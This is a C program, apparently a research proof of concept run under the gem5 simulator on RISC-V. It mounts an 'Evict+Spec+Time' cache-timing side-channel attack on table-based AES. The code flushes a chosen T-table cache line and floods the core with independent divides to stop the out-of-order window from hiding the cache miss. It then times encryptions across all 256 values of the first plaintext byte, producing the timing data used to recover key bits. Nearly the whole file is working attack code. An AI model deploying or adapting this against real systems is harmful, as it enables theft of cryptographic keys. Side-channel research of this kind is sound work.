/* Evict+Spec+Time: Evict+Time plus a contention gadget around the timed
 * victim call. The gadget issues CONTENTION independent long-latency integer
 * divides that saturate the IQ/ROB (gem5's IntDiv FU is slow + unpipelined),
 * collapsing the out-of-order window so the victim's first-round cache miss
 * can no longer be overlapped -> the timing signal is amplified.
 *
 * argv: [target_line] [trials] [contention_ops]
 */
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include "aes_core.h"

static inline uint64_t rdcycle(void){ uint64_t c; asm volatile("rdcycle %0":"=r"(c)); return c; }
static inline void flush(volatile void*p){
    asm volatile("cbo.flush (%0)"::"r"(p):"memory");
    asm volatile("fence rw,rw":::"memory");
}
static uint64_t rng;
static inline uint64_t xs(void){ rng^=rng<<13; rng^=rng>>7; rng^=rng<<17; return rng; }

static const uint8_t KEY[16]={0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
                              0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f};

#define MAXC 512
static volatile uint64_t gsink;

int main(int argc,char**argv){
    int target_line = (argc>1)? atoi(argv[1]) : 0;
    int trials      = (argc>2)? atoi(argv[2]) : 32;
    int cops        = (argc>3)? atoi(argv[3]) : 128;
    if(cops>MAXC) cops=MAXC;
    rng = 0x12345678abcdefULL;

    aes_gen_tables();
    uint32_t rk[44]; aes_key_expand(KEY,rk);
    uint8_t *te0 = (uint8_t*)aes_te0_base();
    volatile void *tgt = te0 + target_line*64;

    printf("EVICT_SPEC_TIME target_line=%d trials=%d cops=%d k0=0x%02x\n",
           target_line,trials,cops,KEY[0]);

    /* independent dividends/divisors so the divides don't form a dep chain */
    uint64_t num[MAXC], den[MAXC], acc[MAXC];
    for(int i=0;i<MAXC;i++){ num[i]=0x9e3779b97f4a7c15ULL*(i+1); den[i]=(i*2+3); }

    uint8_t pt[16],ct[16];
    for(int p0=0;p0<256;p0++){
        uint64_t total=0;
        for(int t=0;t<trials;t++){
            for(int i=1;i<16;i++) pt[i]=(uint8_t)xs();
            pt[0]=(uint8_t)p0;
            flush(tgt);
            asm volatile("fence rw,rw":::"memory");
            uint64_t c0=rdcycle();
            /* --- contention gadget: independent long-latency divides --- */
            for(int i=0;i<cops;i++){
                acc[i] = num[i] / den[i];   /* independent -> fill IQ/ROB */
            }
            /* victim runs while the divide storm is still draining */
            aes_encrypt(pt,ct,rk);
            uint64_t c1=rdcycle();
            /* consume gadget + ct so nothing is optimized out */
            uint64_t s=0; for(int i=0;i<cops;i++) s^=acc[i];
            gsink ^= s ^ ct[0];
            total += (c1-c0);
        }
        printf("%d %llu\n", p0, (unsigned long long)(total/trials));
    }
    printf("DONE gsink=%llu\n",(unsigned long long)gsink);
    return 0;
}
